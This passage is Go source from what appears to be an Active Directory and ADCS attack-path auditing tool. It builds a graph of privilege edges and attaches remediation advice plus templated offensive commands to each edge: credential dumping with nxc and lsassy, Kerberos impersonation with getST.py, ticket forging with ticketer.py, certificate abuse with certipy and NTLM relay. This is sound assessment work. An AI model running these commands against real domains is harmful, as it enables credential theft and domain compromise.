package graph

import (
	"fmt"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/acl"
	"github.com/Adarsh-S-R/KeylineAD/internal/adcs"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/Adarsh-S-R/KeylineAD/internal/relay"
)

// Build constructs an in-memory AD + ADCS attack graph from ScanData and resolves Tier-0 paths.
func Build(data *model.ScanData) *Graph {
	g := &Graph{}
	if data == nil {
		return g
	}

	domainFQDN := ""
	domainSID := ""
	domainDN := ""
	if data.Domain != nil {
		domainFQDN = strings.ToUpper(data.Domain.FQDN)
		domainSID = data.Domain.SID
	}
	if domainFQDN == "" {
		domainFQDN = "UNKNOWN.LOCAL"
	}

	nodeMap := map[string]*Node{}
	dnToID := map[string]string{}
	hostToID := map[string]string{}
	dcSIDs := map[string]bool{}
	for _, dc := range data.DCs {
		if dc.SID != "" {
			dcSIDs[dc.SID] = true
		}
	}
	edgeSeen := map[string]bool{}

	addNode := func(n Node) {
		if n.ID == "" {
			return
		}
		if existing, ok := nodeMap[n.ID]; ok {
			if n.IsTier0 {
				existing.IsTier0 = true
			}
			if existing.Name == "" {
				existing.Name = n.Name
			}
			if existing.DN == "" {
				existing.DN = n.DN
			}
			return
		}
		copyNode := n
		nodeMap[n.ID] = &copyNode
		if n.DN != "" {
			dnToID[strings.ToLower(n.DN)] = n.ID
		}
	}

	addEdge := func(src, tgt, kind string, isACL, inherited bool, proof, poc, rem string) {
		if src == "" || tgt == "" || src == tgt {
			return
		}
		key := src + "|" + kind + "|" + tgt
		if edgeSeen[key] {
			return
		}
		edgeSeen[key] = true
		g.Edges = append(g.Edges, Edge{
			ID:          fmt.Sprintf("e-%d", len(g.Edges)+1),
			Source:      src,
			Target:      tgt,
			Kind:        kind,
			IsACL:       isACL,
			Inherited:   inherited,
			Proof:       proof,
			PoC:         poc,
			Remediation: rem,
		})
	}

	ensurePrincipalNode := func(sid, name, kind string) string {
		if sid == "" {
			return ""
		}
		if _, ok := nodeMap[sid]; !ok {
			if name == "" {
				name = acl.WellKnownSIDName(sid)
			}
			if kind == "" || kind == "Unknown" {
				kind = "Group"
			}
			addNode(Node{
				ID:      sid,
				Kind:    kind,
				Name:    name,
				Domain:  domainFQDN,
				IsTier0: isPrivPrincipalSID(sid, domainSID),
				Enabled: true,
			})
		}
		return sid
	}

	// Domain Root Node
	if data.Domain != nil {
		domID := domainSID
		if domID == "" {
			domID = "DOMAIN:" + domainFQDN
		}
		domainDN = dnFromFQDN(domainFQDN)
		addNode(Node{
			ID:      domID,
			Kind:    "Domain",
			Name:    domainFQDN,
			DN:      domainDN,
			Domain:  domainFQDN,
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"functionalLevel": data.Domain.DomainFunctionalLevel,
				"maq":             data.Domain.MachineAccountQuota,
				"recycleBin":      data.Domain.IsRecycleBinEnabled,
			},
		})
	}

	// Domain Controllers (Tier-0 Computers)
	dcDNs := map[string]bool{}
	for _, dc := range data.DCs {
		dcDNs[strings.ToLower(dc.DN)] = true
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		name := dc.Hostname
		if name == "" {
			name = id
		}
		addNode(Node{
			ID:      id,
			Kind:    "Computer",
			Name:    strings.ToUpper(name),
			DN:      dc.DN,
			Domain:  domainFQDN,
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"isDC": true,
				"os":   dc.OperatingSystem,
				"rodc": dc.IsRODC,
			},
		})
		if dc.Hostname != "" {
			hostToID[strings.ToLower(dc.Hostname)] = id
			short := strings.Split(strings.ToLower(dc.Hostname), ".")[0]
			hostToID[short] = id
		}
	}

	// Users
	samToAccountID := map[string]string{}
	for _, a := range data.Accounts {
		id := a.SID
		if id == "" {
			id = "USER:" + strings.ToUpper(a.SAMAccountName)
		}
		if a.SAMAccountName != "" {
			samToAccountID[strings.ToLower(a.SAMAccountName)] = id
		}
		tier0 := isPrivPrincipalSID(id, domainSID) || a.AdminCount > 0
		addNode(Node{
			ID:      id,
			Kind:    "User",
			Name:    qualifyName(a.SAMAccountName, domainFQDN),
			DN:      a.DN,
			Domain:  domainFQDN,
			IsTier0: tier0,
			Enabled: a.IsEnabled,
			Props: map[string]any{
				"hasspn":         len(a.SPNs) > 0,
				"dontreqpreauth": a.UAC&0x400000 != 0,
				"admincount":     a.AdminCount > 0,
				"delegation":     a.DelegationType,
			},
		})
	}

	// Computers
	for _, c := range data.Computers {
		if dcDNs[strings.ToLower(c.DN)] {
			continue
		}
		id := c.SID
		if id == "" {
			id = "COMP:" + strings.ToUpper(c.Name)
		}
		addNode(Node{
			ID:      id,
			Kind:    "Computer",
			Name:    strings.ToUpper(c.Name + "." + domainFQDN),
			DN:      c.DN,
			Domain:  domainFQDN,
			IsTier0: c.DelegationType == "unconstrained",
			Enabled: c.IsEnabled,
			Props: map[string]any{
				"os":         c.OperatingSystem,
				"hasLaps":    c.HasLAPS,
				"delegation": c.DelegationType,
			},
		})
		short := strings.ToLower(strings.TrimSuffix(c.Name, "$"))
		hostToID[short] = id
		hostToID[short+"."+strings.ToLower(domainFQDN)] = id
	}

	// Groups
	for _, grp := range data.Groups {
		id := grp.SID
		if id == "" {
			id = "GROUP:" + strings.ToUpper(grp.SAMAccountName)
		}
		tier0 := grp.IsPrivileged || isPrivPrincipalSID(id, domainSID) ||
			strings.EqualFold(grp.SAMAccountName, "DnsAdmins") ||
			strings.EqualFold(grp.SAMAccountName, "Group Policy Creator Owners")
		addNode(Node{
			ID:      id,
			Kind:    "Group",
			Name:    qualifyName(grp.SAMAccountName, domainFQDN),
			DN:      grp.DN,
			Domain:  domainFQDN,
			IsTier0: tier0,
			Enabled: true,
			Props: map[string]any{
				"admincount": grp.AdminCount > 0,
				"members":    len(grp.Members),
			},
		})
	}

	// Well-known low-priv groups often used as ACL start principals
	if domainSID != "" {
		ensurePrincipalNode(domainSID+"-513", "Domain Users@"+domainFQDN, "Group")
		ensurePrincipalNode(domainSID+"-515", "Domain Computers@"+domainFQDN, "Group")
	}
	ensurePrincipalNode("S-1-5-11", "NT AUTHORITY\\Authenticated Users", "Group")
	ensurePrincipalNode("S-1-1-0", "Everyone", "Group")

	// OUs & GPOs
	gpoByGUID := map[string]string{}
	for _, gpo := range data.GPOs {
		id := "GPO:" + strings.Trim(strings.ToUpper(gpo.GUID), "{}")
		// A GPO with both user and computer settings disabled (flags=3) applies
		// nowhere, so its links give no control: it gets a node but no GPLink edges.
		allDisabled := gpo.Flags&3 == 3
		if !allDisabled {
			gpoByGUID[strings.Trim(strings.ToLower(gpo.GUID), "{}")] = id
		}
		addNode(Node{
			ID:      id,
			Kind:    "GPO",
			Name:    gpo.Name,
			DN:      gpo.DN,
			Domain:  domainFQDN,
			IsTier0: false,
			Enabled: !allDisabled,
			Props:   map[string]any{"flags": gpo.Flags},
		})
	}
	for _, ou := range data.OUs {
		id := "OU:" + strings.ToUpper(ou.DN)
		isDCs := strings.Contains(strings.ToLower(ou.DN), "ou=domain controllers,")
		addNode(Node{
			ID:      id,
			Kind:    "OU",
			Name:    ou.Name,
			DN:      ou.DN,
			Domain:  domainFQDN,
			IsTier0: isDCs,
			Enabled: true,
		})
		enforced := map[string]bool{}
		for _, l := range ou.GPLinks {
			if l.Enforced && !l.Disabled {
				enforced[strings.Trim(strings.ToLower(l.GUID), "{}")] = true
			}
		}
		for _, rawGUID := range ou.LinkedGPOs {
			clean := strings.Trim(strings.ToLower(rawGUID), "{}")
			if gpoID, ok := gpoByGUID[clean]; ok {
				proof := "GPO linked to OU " + ou.Name
				if enforced[clean] {
					proof += " (enforced: applies even below OUs that block inheritance)"
				}
				addEdge(gpoID, id, "GPLink", false, false, proof,
					"SharpGPOAbuse / pyGPOAbuse if principal controls GPO",
					"Restrict Edit/Write rights on linked GPO and OU")
			}
		}
	}
	// Domain-root links: a GPO linked here applies to every computer and user in
	// the domain (unless an OU blocks inheritance and the link is not enforced).
	if data.Domain != nil {
		domID := domainSID
		if domID == "" {
			domID = "DOMAIN:" + domainFQDN
		}
		for _, l := range data.DomainGPLinks {
			if l.Disabled {
				continue
			}
			clean := strings.Trim(strings.ToLower(l.GUID), "{}")
			if gpoID, ok := gpoByGUID[clean]; ok {
				proof := "GPO linked to the domain root " + domainFQDN
				if l.Enforced {
					proof += " (enforced)"
				}
				addEdge(gpoID, domID, "GPLink", false, false, proof,
					"SharpGPOAbuse --AddComputerTask / pyGPOAbuse if principal controls GPO (runs on every domain computer, DCs included)",
					"Restrict Edit/Write rights on domain-linked GPOs to Tier-0 admins")
			}
		}
	}

	// OU Contains edges (OU -> child OU / User / Computer / Group)
	for _, n := range nodeMap {
		if n.DN == "" {
			continue
		}
		if n.Kind != "OU" && n.Kind != "User" && n.Kind != "Computer" && n.Kind != "Group" {
			continue
		}
		parentDN := parentDNOf(n.DN)
		if parentDN == "" {
			continue
		}
		if ouID, ok := dnToID[strings.ToLower(parentDN)]; ok && ouID != n.ID {
			if parentNode := nodeMap[ouID]; parentNode != nil && parentNode.Kind == "OU" {
				addEdge(ouID, n.ID, "Contains", false, false,
					"OU container governs "+n.Name,
					"",
					"Keep Tier-0 accounts and servers isolated in protected Tier-0 OUs")
			}
		}
	}

	// MemberOf edges (Account.MemberOf + primaryGroupID + Computer.MemberOf + Group.Members)
	memberEdgeMeta := func(tgtID, defaultProof string) (proof, poc, rem string) {
		switch tgtID {
		case "S-1-5-32-551":
			return "Backup Operators grants SeBackupPrivilege (SAM/SYSTEM/ntds.dit extraction on DCs)",
				"nxc smb <dc> -u '<user>' -p '<pass>' -M backup_operator",
				"Remove non-essential accounts from Builtin Backup Operators"
		case "S-1-5-32-580":
			return "Grants WinRM / PowerShell Remoting access (TCP 5985)",
				"evil-winrm -i <dc> -u '<user>' -p '<pass>'",
				"Restrict Remote Management Users membership to authorized administrators"
		default:
			return defaultProof, "", ""
		}
	}
	if rmID := "S-1-5-32-580"; nodeMap[rmID] != nil {
		if nodeMap[rmID].Props == nil {
			nodeMap[rmID].Props = map[string]any{}
		}
		nodeMap[rmID].Props["winrm"] = true
	}
	addMemberEdge := func(src, tgt, defaultProof string) {
		proof, poc, rem := memberEdgeMeta(tgt, defaultProof)
		addEdge(src, tgt, "MemberOf", false, false, proof, poc, rem)
	}

	for _, a := range data.Accounts {
		src := a.SID
		if src == "" {
			src = "USER:" + strings.ToUpper(a.SAMAccountName)
		}
		if a.PrimaryGroupID > 0 && domainSID != "" {
			pgSID := fmt.Sprintf("%s-%d", domainSID, a.PrimaryGroupID)
			ensurePrincipalNode(pgSID, "", "Group")
			addMemberEdge(src, pgSID, "Primary group membership")
		}
		for _, grpDN := range a.MemberOf {
			if tgt, ok := dnToID[strings.ToLower(grpDN)]; ok {
				addMemberEdge(src, tgt, "Direct group membership")
			}
		}
	}
	for _, c := range data.Computers {
		src := c.SID
		if src == "" {
			src = "COMP:" + strings.ToUpper(c.Name)
		}
		if c.PrimaryGroupID > 0 && domainSID != "" {
			pgSID := fmt.Sprintf("%s-%d", domainSID, c.PrimaryGroupID)
			ensurePrincipalNode(pgSID, "", "Group")
			addMemberEdge(src, pgSID, "Computer primary group membership")
		}
		for _, grpDN := range c.MemberOf {
			if tgt, ok := dnToID[strings.ToLower(grpDN)]; ok {
				addMemberEdge(src, tgt, "Computer group membership")
			}
		}
	}
	for _, grp := range data.Groups {
		tgt := grp.SID
		if tgt == "" {
			tgt = "GROUP:" + strings.ToUpper(grp.SAMAccountName)
		}
		for _, memDN := range grp.Members {
			if src, ok := dnToID[strings.ToLower(memDN)]; ok {
				addMemberEdge(src, tgt, "Group member attribute")
			}
		}
	}

	// Delegation edges (Constrained + RBCD)
	resolveSPNTarget := func(spn string) string {
		parts := strings.Split(spn, "/")
		if len(parts) < 2 {
			return ""
		}
		host := strings.ToLower(strings.Split(parts[1], ":")[0])
		if id, ok := hostToID[host]; ok {
			return id
		}
		short := strings.Split(host, ".")[0]
		return hostToID[short]
	}

	for _, a := range data.Accounts {
		src := a.SID
		t2a4d := "Constrained without T2A4D"
		if a.UAC&0x1000000 != 0 {
			t2a4d = "Protocol Transition T2A4D"
		}
		for _, spn := range a.AllowedToDelegateTo {
			if tgt := resolveSPNTarget(spn); tgt != "" {
				addEdge(src, tgt, "AllowedToDelegate", false, false,
					fmt.Sprintf("msDS-AllowedToDelegateTo=%s [%s]", spn, t2a4d),
					fmt.Sprintf("getST.py -spn '%s' -impersonate Administrator '%s/%s'", spn, domainFQDN, a.SAMAccountName),
					"Remove unconstrained/protocol-transition delegation or mark targets sensitive")
			}
		}
		for _, allowedSID := range a.AllowedToActPrincipals {
			srcID := ensurePrincipalNode(allowedSID, "", "")
			addEdge(srcID, src, "AllowedToAct", true, false,
				"msDS-AllowedToActOnBehalfOfOtherIdentity RBCD ACE",
				fmt.Sprintf("getST.py -spn 'cifs/%s' -impersonate Administrator ...", a.SAMAccountName),
				"Clear msDS-AllowedToActOnBehalfOfOtherIdentity on target object")
		}
	}
	for _, c := range data.Computers {
		src := c.SID
		t2a4d := "Constrained without T2A4D"
		if c.UAC&0x1000000 != 0 {
			t2a4d = "Protocol Transition T2A4D"
		}
		for _, spn := range c.AllowedToDelegateTo {
			if tgt := resolveSPNTarget(spn); tgt != "" {
				addEdge(src, tgt, "AllowedToDelegate", false, false,
					fmt.Sprintf("msDS-AllowedToDelegateTo=%s [%s]", spn, t2a4d),
					fmt.Sprintf("getST.py -spn '%s' -impersonate Administrator '%s/%s$'", spn, domainFQDN, c.Name),
					"Restrict constrained delegation targets or enable Protected Users")
			}
		}
		for _, allowedSID := range c.AllowedToActPrincipals {
			srcID := ensurePrincipalNode(allowedSID, "", "")
			addEdge(srcID, src, "AllowedToAct", true, false,
				"msDS-AllowedToActOnBehalfOfOtherIdentity RBCD ACE",
				fmt.Sprintf("getST.py -spn 'cifs/%s.%s' -impersonate Administrator ...", c.Name, domainFQDN),
				"Clear msDS-AllowedToActOnBehalfOfOtherIdentity on computer object")
		}
	}

	// gMSA retrieval edges (attach to existing account node when present in data.Accounts)
	for _, gmsa := range data.GMSAs {
		tgt := ""
		if gmsa.DN != "" {
			tgt = dnToID[strings.ToLower(gmsa.DN)]
		}
		if tgt == "" {
			tgt = "GMSA:" + strings.ToUpper(gmsa.SAMAccountName)
			addNode(Node{
				ID:      tgt,
				Kind:    "User",
				Name:    qualifyName(gmsa.SAMAccountName, domainFQDN),
				DN:      gmsa.DN,
				Domain:  domainFQDN,
				IsTier0: false,
				Enabled: true,
				Props:   map[string]any{"isGmsa": true},
			})
		} else if existing, ok := nodeMap[tgt]; ok {
			if existing.Props == nil {
				existing.Props = map[string]any{}
			}
			existing.Props["isGmsa"] = true
		}
		for _, sid := range gmsa.PrincipalsAllowedToRetrieve {
			srcID := ensurePrincipalNode(sid, "", "")
			addEdge(srcID, tgt, "ReadGMSAPassword", true, false,
				"msDS-GroupMSAMembership allows password retrieval",
				fmt.Sprintf("bloodyAD get object '%s' --attr msDS-ManagedPassword", gmsa.SAMAccountName),
				"Tighten PrincipalsAllowedToRetrieveManagedPassword on gMSA")
		}
	}

	// Owner rights: BlockOwnerImplicitRights (dSHeuristics char 29) and OWNER
	// RIGHTS ACEs decide what an owner, or someone who can take ownership, gets.
	blockOwnerImplicit := acl.BlockOwnerImplicitRights(data.DSHeuristics)
	ownerKind := func(targetID, targetKind string) string {
		if n := nodeMap[targetID]; n != nil {
			if n.Kind == "Computer" {
				return "computer"
			}
			if gm, _ := n.Props["isGmsa"].(bool); gm {
				return "gmsa"
			}
		}
		return targetKind
	}
	// limitedKinds lists the abusable edge kinds that OWNER RIGHTS grants give.
	limitedKinds := func(targetKind, targetName, srcName string, grants []model.ACE) []string {
		seen := map[string]bool{}
		var kinds []string
		for _, a := range grants {
			if k, _, _ := classifyACE(targetKind, targetName, srcName, a); k != "" && k != "WriteOwner" && !seen[k] {
				seen[k] = true
				kinds = append(kinds, k)
			}
		}
		return kinds
	}
	skipPrincipal := func(sid string) bool {
		switch sid {
		case acl.OwnerRightsSID, "S-1-3-0", "S-1-5-18": // OWNER RIGHTS, CREATOR OWNER, SYSTEM are not attackers
			return true
		}
		return sid == "" || dcSIDs[sid] || isPrivPrincipalSID(sid, domainSID)
	}

	// Helper to emit ACL attack edges from parsed ACEs, plus the owner's edge
	// when ownerSID is known.
	emitACLAttackEdges := func(targetID, targetName, targetKind string, aces []model.ACE, ownerSID string) {
		objKind := ownerKind(targetID, targetKind)
		for _, ace := range aces {
			if !ace.IsAllow || skipPrincipal(ace.PrincipalSID) {
				continue
			}
			// CA host computer account owns/manages its CA service by default.
			if targetKind == "ca" && ace.PrincipalType == "Computer" {
				continue
			}
			srcID := ensurePrincipalNode(ace.PrincipalSID, ace.PrincipalName, ace.PrincipalType)
			srcName := nodeMap[srcID].Name
			kind, poc, rem := classifyACE(targetKind, targetName, srcName, ace)
			if kind == "" {
				continue
			}
			proof := fmt.Sprintf("%s ACE (%s) on %s", strings.Join(ace.Rights, "|"), ace.ObjectType, targetName)
			if kind == "WriteOwner" {
				ok, limited := acl.WriteOwnerLeadsToControl(objKind, aces, blockOwnerImplicit)
				if !ok {
					continue // taking ownership gives nothing here
				}
				if limited != nil {
					kinds := limitedKinds(targetKind, targetName, srcName, limited)
					if len(kinds) == 0 {
						continue
					}
					kind = "WriteOwnerLimitedRights"
					proof += "; as owner it would only get the OWNER RIGHTS grants: " + strings.Join(kinds, ", ")
				}
			}
			addEdge(srcID, targetID, kind, true, ace.IsInherited, proof, poc, rem)
		}
		if ownerSID == "" || skipPrincipal(ownerSID) {
			return
		}
		if n := nodeMap[ownerSID]; n != nil && n.IsTier0 {
			return
		}
		access := acl.EffectiveOwnerAccess(objKind, aces, blockOwnerImplicit, false)
		srcID := ensurePrincipalNode(ownerSID, "", "")
		srcName := nodeMap[srcID].Name
		if access.Implicit {
			addEdge(srcID, targetID, "Owns", true, false,
				"Owner of "+targetName+": implicit READ_CONTROL and WRITE_DAC (can grant itself full control)",
				fmt.Sprintf("bloodyAD -u '%s' -p <pass> add genericAll '%s' '%s'", srcName, targetName, srcName),
				"Set the owner of "+targetName+" to Domain Admins; for computers, consider enforcing BlockOwnerImplicitRights")
			return
		}
		if kinds := limitedKinds(targetKind, targetName, srcName, access.Limited); len(kinds) > 0 {
			addEdge(srcID, targetID, "OwnsLimitedRights", true, false,
				"Owner of "+targetName+" but "+access.Reason+"; the owner still gets: "+strings.Join(kinds, ", "),
				fmt.Sprintf("Abuse the OWNER RIGHTS grant on '%s' (%s)", targetName, strings.Join(kinds, ", ")),
				"Remove or narrow the OWNER RIGHTS ACE on "+targetName+" and set a Tier-0 owner")
		}
	}

	// ObjectACLs (Domain root, AdminSDHolder, PKI containers, privileged users/groups)
	for _, objACL := range data.ACLs {
		tgtID := dnToID[strings.ToLower(objACL.ObjectDN)]
		tgtName := objACL.ObjectDN
		if tgtID == "" {
			tgtID = "ACL:" + strings.ToUpper(objACL.ObjectDN)
			kind := "Container"
			if objACL.ObjectType == "domain" && domainSID != "" {
				tgtID = domainSID
				kind = "Domain"
			}
			addNode(Node{
				ID:      tgtID,
				Kind:    kind,
				Name:    shortDNName(objACL.ObjectDN),
				DN:      objACL.ObjectDN,
				Domain:  domainFQDN,
				IsTier0: objACL.ObjectType == "domain" || objACL.ObjectType == "adminsdholder" || objACL.ObjectType == "pki",
				Enabled: true,
			})
			tgtName = nodeMap[tgtID].Name
		} else if n, ok := nodeMap[tgtID]; ok {
			tgtName = n.Name
		}
		emitACLAttackEdges(tgtID, tgtName, objACL.ObjectType, objACL.ACEs, objACL.OwnerSID)
	}

	for _, dc := range data.DCs {
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		emitACLAttackEdges(id, dc.Hostname, "computer", dc.ACEs, "")
	}

	// Host-level access & active session edges (AdminTo, CanRDP, CanPSRemote, ExecuteDCOM, HasSession)
	resolveSessionUser := func(raw string) string {
		s := strings.TrimSpace(raw)
		if s == "" || strings.EqualFold(s, "ANONYMOUS LOGON") {
			return ""
		}
		if strings.HasPrefix(strings.ToUpper(s), "S-1-") {
			return ensurePrincipalNode(s, "", "User")
		}
		if idx := strings.LastIndex(s, `\`); idx >= 0 {
			s = s[idx+1:]
		}
		if idx := strings.Index(s, "@"); idx >= 0 {
			s = s[:idx]
		}
		if strings.HasSuffix(s, "$") {
			return ""
		}
		return samToAccountID[strings.ToLower(s)]
	}
	emitHostAccess := func(hostID, hostName string, admins, rdp, psr, dcom, sessions []string) {
		addHostPriv := func(sids []string, kind, proof, poc, rem string) {
			for _, sid := range sids {
				if sid == "" || sid == hostID || isPrivPrincipalSID(sid, domainSID) {
					continue
				}
				srcID := ensurePrincipalNode(sid, "", "")
				addEdge(srcID, hostID, kind, false, false, proof, poc, rem)
			}
		}
		addHostPriv(admins, "AdminTo",
			"Member of local Administrators on "+hostName,
			fmt.Sprintf("nxc smb %s -u '<user>' -p '<pass>' --sam --lsa", hostName),
			"Remove non-Tier0 groups/users from local Administrators on "+hostName)
		addHostPriv(rdp, "CanRDP",
			"Member of Remote Desktop Users on "+hostName,
			fmt.Sprintf("xfreerdp3 /v:%s /u:'<user>' /p:'<pass>' /cert:ignore", hostName),
			"Restrict Remote Desktop Users membership on "+hostName)
		addHostPriv(psr, "CanPSRemote",
			"Member of Remote Management Users (WinRM) on "+hostName,
			fmt.Sprintf("evil-winrm -i %s -u '<user>' -p '<pass>'", hostName),
			"Restrict Remote Management Users membership on "+hostName)
		addHostPriv(dcom, "ExecuteDCOM",
			"Member of Distributed COM Users on "+hostName,
			fmt.Sprintf("impacket-dcomexec '<domain>/<user>:<pass>@%s'", hostName),
			"Restrict Distributed COM Users membership on "+hostName)
		for _, rawUser := range sessions {
			if tgtUser := resolveSessionUser(rawUser); tgtUser != "" && tgtUser != hostID {
				userName := nodeMap[tgtUser].Name
				addEdge(hostID, tgtUser, "HasSession", false, false,
					"Active logon session for "+userName+" on "+hostName,
					fmt.Sprintf("nxc smb %s -u '<admin>' -p '<pass>' -M lsassy", hostName),
					"Avoid logging Tier-0 admins onto workstations; use Protected Users and Credential Guard")
			}
		}
	}
	for _, dc := range data.DCs {
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		emitHostAccess(id, dc.Hostname, dc.LocalAdmins, dc.CanRDP, dc.CanPSRemote, dc.ExecuteDCOM, dc.ActiveSessions)
	}
	for _, c := range data.Computers {
		if dcDNs[strings.ToLower(c.DN)] {
			continue
		}
		id := c.SID
		if id == "" {
			id = "COMP:" + strings.ToUpper(c.Name)
		}
		hostLabel := c.DNSHostName
		if hostLabel == "" {
			hostLabel = c.Name
		}
		emitHostAccess(id, hostLabel, c.LocalAdmins, c.CanRDP, c.CanPSRemote, c.ExecuteDCOM, c.ActiveSessions)
	}
	for _, ou := range data.OUs {
		id := "OU:" + strings.ToUpper(ou.DN)
		emitACLAttackEdges(id, ou.Name, "ou", ou.ACEs, "")
	}
	for _, gpo := range data.GPOs {
		id := "GPO:" + strings.Trim(strings.ToUpper(gpo.GUID), "{}")
		emitACLAttackEdges(id, gpo.Name, "gpo", gpo.ACEs, "")
	}

	// BitLocker recovery password exposure edges (msFVE-RecoveryInformation -> owning Computer)
	for _, bl := range data.BitLockerRecoveryACLs {
		compDN := parentDNOf(bl.ObjectDN)
		if compDN == "" {
			continue
		}
		tgtID := dnToID[strings.ToLower(compDN)]
		tgtName := shortDNName(compDN)
		if tgtID == "" {
			tgtID = "COMP:" + strings.ToUpper(strings.TrimSuffix(tgtName, "$"))
			addNode(Node{
				ID:      tgtID,
				Kind:    "Computer",
				Name:    strings.ToUpper(tgtName + "." + domainFQDN),
				DN:      compDN,
				Domain:  domainFQDN,
				Enabled: true,
			})
		} else if n := nodeMap[tgtID]; n != nil {
			tgtName = n.Name
		}
		for _, ace := range bl.ACEs {
			if !ace.IsAllow || ace.PrincipalSID == "" || dcSIDs[ace.PrincipalSID] || isPrivPrincipalSID(ace.PrincipalSID, domainSID) {
				continue
			}
			m := ace.AccessMask
			ot := strings.ToLower(ace.ObjectType)
			readRecovery := m&0x10 != 0 && (ot == "" || strings.Contains(ot, "ea715d30-8f53-40d0-bd1e-6109186d782c"))
			if m&(0x10000000|0x80000000) == 0 && !readRecovery && !(m&0x100 != 0 && ot == "") {
				continue
			}
			srcID := ensurePrincipalNode(ace.PrincipalSID, ace.PrincipalName, ace.PrincipalType)
			addEdge(srcID, tgtID, "ReadBitLockerRecovery", true, ace.IsInherited,
				"Readable msFVE-RecoveryInformation password for "+tgtName,
				fmt.Sprintf("bloodyAD -u '%s' -p <pass> get search --base '%s' --filter '(objectClass=msFVE-RecoveryInformation)' --attr msFVE-RecoveryPassword", nodeMap[srcID].Name, compDN),
				"Restrict ReadProperty on msFVE-RecoveryInformation objects to Tier-0 administrators only")
		}
	}

	// Trust relationships (SameForestTrust & CrossForestTrust / SID filtering exposure)
	if domTargetID := domainSID; domTargetID != "" || data.Domain != nil {
		if domTargetID == "" {
			domTargetID = "DOMAIN:" + domainFQDN
		}
		for _, tr := range data.Trusts {
			if tr.PartnerDN == "" || !tr.IsActive {
				continue
			}
			partnerID := "DOMAIN:" + strings.ToUpper(tr.PartnerDN)
			addNode(Node{
				ID:      partnerID,
				Kind:    "Domain",
				Name:    strings.ToLower(tr.PartnerDN),
				DN:      dnFromFQDN(tr.PartnerDN),
				Domain:  strings.ToLower(tr.PartnerDN),
				IsTier0: false,
				Enabled: true,
				Props: map[string]any{
					"trustDirection":  tr.TrustDirection,
					"trustAttributes": tr.TrustAttributes,
				},
			})
			withinForest := tr.TrustAttributes&0x20 != 0
			noSIDFilter := tr.TrustType == 2 && !withinForest && tr.TrustAttributes&0x4 == 0
			if withinForest {
				if tr.TrustDirection&2 != 0 || tr.TrustDirection == 0 {
					addEdge(domTargetID, partnerID, "SameForestTrust", false, false,
						"Intra-forest bidirectional/outbound trust (ExtraSids / raiseChild escalation)",
						fmt.Sprintf("raiseChild.py '%s/Administrator:<pass>'", domainFQDN),
						"Treat child and parent domains within the same AD forest as a single security boundary")
				}
				if tr.TrustDirection&1 != 0 {
					addEdge(partnerID, domTargetID, "SameForestTrust", false, false,
						"Intra-forest inbound trust (child DC compromise compromises forest root via Enterprise Admins SID 519)",
						fmt.Sprintf("raiseChild.py '%s/Administrator:<pass>'", tr.PartnerDN),
						"Enforce Tier-0 isolation across all child DCs in the forest")
				}
			} else if noSIDFilter {
				if tr.TrustDirection&1 != 0 {
					addEdge(partnerID, domTargetID, "CrossForestTrust", false, false,
						"Trust lacks SID filtering (QUARANTINED_DOMAIN disabled or TREAT_AS_EXTERNAL); RID >= 1000 SIDHistory injection possible",
						fmt.Sprintf("ticketer.py -domain %s -aesKey <krbtgt_aes> -extra-sid <target_domain_sid>-<rid_ge_1000> <user>", tr.PartnerDN),
						"Enable SID filtering (netdom trust /quarantine:yes) and remove TREAT_AS_EXTERNAL")
				}
				if tr.TrustDirection&2 != 0 {
					addEdge(domTargetID, partnerID, "CrossForestTrust", false, false,
						"Outbound trust without SID filtering (trustAttributes="+fmt.Sprintf("0x%x", tr.TrustAttributes)+")",
						fmt.Sprintf("ticketer.py -domain %s -aesKey <krbtgt_aes> -extra-sid <partner_sid>-<rid_ge_1000> <user>", domainFQDN),
						"Enable SID filtering (Set-ADTrust -SIDFilteringQuarantined Enabled)")
				}
			}
		}
	}

	// ADCS Nodes & ESC Escalation Edges
	domTargetID := domainSID
	if domTargetID == "" && data.Domain != nil {
		domTargetID = "DOMAIN:" + domainFQDN
	}
	var caIDs []string
	for _, ca := range data.CAs {
		caID := "CA:" + strings.ToUpper(ca.Name)
		addNode(Node{
			ID:      caID,
			Kind:    "EnterpriseCA",
			Name:    ca.Name,
			DN:      ca.DN,
			Domain:  domainFQDN,
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"dnsName": ca.DNSName,
				"esc6":    ca.ArbitrarySANAllowed,
				"esc16":   ca.SIDSecurityExtensionDisabled,
			},
		})
		caIDs = append(caIDs, caID)
		emitACLAttackEdges(caID, ca.Name, "ca", ca.ACEs, "")

		// CA-level ESCs end in domain logon with the issued certificate, which
		// DCs only accept from CAs in the NTAuth store.
		ntauth := adcs.NTAuthTrusted(data, ca)
		if ca.ArbitrarySANAllowed && ntauth && domTargetID != "" {
			lowPriv := firstLowPrivGroup(domainSID)
			addEdge(lowPriv, caID, "ESC6", true, false,
				"CA sets EDITF_ATTRIBUTESUBJECTALTNAME2 allowing arbitrary SAN",
				fmt.Sprintf("certipy req -u user@%s -p pass -ca '%s' -template User -upn Administrator@%s", domainFQDN, ca.Name, domainFQDN),
				"Disable EDITF_ATTRIBUTESUBJECTALTNAME2 on CA policy EditFlags")
		}
		if ca.WebEnrollmentNTLMNoBinding != nil && *ca.WebEnrollmentNTLMNoBinding && ntauth && domTargetID != "" {
			lowPriv := firstLowPrivGroup(domainSID)
			addEdge(lowPriv, caID, "ESC8", false, false,
				"HTTP/HTTPS /certsrv/ allows NTLM without EPA",
				fmt.Sprintf("impacket-ntlmrelayx -t http://%s/certsrv/certfnsh.asp -smb2support --adcs", ca.DNSName),
				"Disable Web Enrollment or enforce HTTPS + EPA")
		}
		if ca.RPCInterfaceUnencrypted != nil && *ca.RPCInterfaceUnencrypted && ntauth && domTargetID != "" {
			lowPriv := firstLowPrivGroup(domainSID)
			addEdge(lowPriv, caID, "ESC11", false, false,
				"CA ICPR RPC interface allows unencrypted requests (IF_ENFORCEENCRYPTICERTREQUEST disabled)",
				fmt.Sprintf("certipy relay -target 'rpc://%s' -ca '%s' -template DomainController", ca.DNSName, ca.Name),
				"Enable IF_ENFORCEENCRYPTICERTREQUEST on CA InterfaceFlags and restart certsvc")
		}
	}

